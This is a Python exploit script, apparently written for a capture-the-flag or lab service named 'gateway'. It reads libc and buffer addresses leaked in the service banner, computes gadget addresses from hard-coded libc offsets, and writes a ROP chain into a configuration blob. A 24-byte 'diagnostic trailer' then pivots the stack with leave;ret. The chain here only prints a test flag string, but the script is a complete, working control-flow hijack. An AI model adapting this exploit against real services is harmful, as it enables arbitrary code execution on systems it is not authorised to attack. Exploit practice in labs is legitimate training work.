import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_puts_fflush():
    host, port = get_target()
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    puts_addr = libc_base + 0x80e50
    fflush_addr = libc_base + 0x7f130
    exit_addr = libc_base + 0x455f0
    leave_ret = libc_base + 0x4da83

    msg = b"FLAG_TEST_12345\x00"
    msg_addr = blob_addr + 0x10

    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(msg)] = msg

    fake_rbp = blob_addr + 0x108
    rop = [
        0,                  # popped into RBP by leave
        pop_rdi,            # pop rdi ; ret
        msg_addr,           # arg1: msg_addr
        puts_addr,          # puts(msg_addr)
        pop_rdi,
        0,                  # arg1: 0 (flush all)
        fflush_addr,        # fflush(0)
        pop_rdi,
        0,
        exit_addr,          # exit(0)
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x108:0x108+len(rop_bytes)] = rop_bytes

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    print("[*] Trailer sent! Waiting for output...")
    try:
        res = s.recv(1024)
        print(f"[!] RECEIVED: {repr(res)}")
    except Exception as e:
        print(f"[-] Recv exc: {e}")
    s.close()

if __name__ == '__main__':
    test_puts_fflush()
